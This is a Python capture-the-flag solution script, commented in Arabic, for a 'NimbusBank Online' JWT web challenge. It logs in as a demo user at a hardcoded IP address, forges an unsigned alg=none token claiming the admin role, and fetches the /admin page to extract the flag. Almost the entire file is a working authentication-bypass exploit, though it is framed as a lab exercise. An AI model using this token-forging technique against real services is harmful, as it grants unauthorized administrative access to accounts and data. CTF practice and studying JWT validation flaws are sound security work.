#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
NimbusBank Online — JWT  (Web, port 8006, 300pt)
كوكي الجلسة JWT موقّع بـHS256، لكن الخادم يقبل أيضًا رأس alg=none (بلا توقيع).
نسجّل الدخول كـ bob (customer)، ثم نزوّر توكِن role=admin برأس alg=none ونصل
لوحة العمليات /admin حيث "Vault release token" = العلم.
"""
import sys, base64, json, urllib.request, urllib.error, re
try: sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception: pass

HOST = "http://18.185.109.103:8006"
DEMO_USER, DEMO_PASS = "bob", "Passw0rd!"

def b64u(b: bytes) -> bytes:
    return base64.urlsafe_b64encode(b).rstrip(b"=")

def login_token():
    data = urllib.parse.urlencode({"username": DEMO_USER, "password": DEMO_PASS}).encode()
    req = urllib.request.Request(HOST + "/login", data=data)
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k): return None
    op = urllib.request.build_opener(NoRedirect)
    try:
        op.open(req, timeout=15)
    except urllib.error.HTTPError as e:
        sc = e.headers.get("Set-Cookie", "")
        m = re.search(r"session=([^;]+)", sc)
        return m.group(1)
    return None

def forge_none():
    header = b64u(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    payload = b64u(json.dumps({"sub": "bob", "role": "admin"}, separators=(",", ":")).encode())
    return (header + b"." + payload + b".").decode()

def get_admin(token):
    req = urllib.request.Request(HOST + "/admin", headers={"Cookie": "session=" + token})
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.read().decode("utf-8", "replace")

def main():
    orig = login_token()
    print("[*] logged in as bob, original token:", (orig or "")[:48] + "...")
    print("[*] original payload:",
          base64.urlsafe_b64decode(orig.split(".")[1] + "==").decode())

    forged = forge_none()
    print("[*] forged alg=none token:", forged)
    body = get_admin(forged)
    m = re.search(r"MOI\{[^}]*\}", body)
    print("[+] FLAG:", m.group(0) if m else "NOT FOUND")

if __name__ == "__main__":
    import urllib.parse
    main()
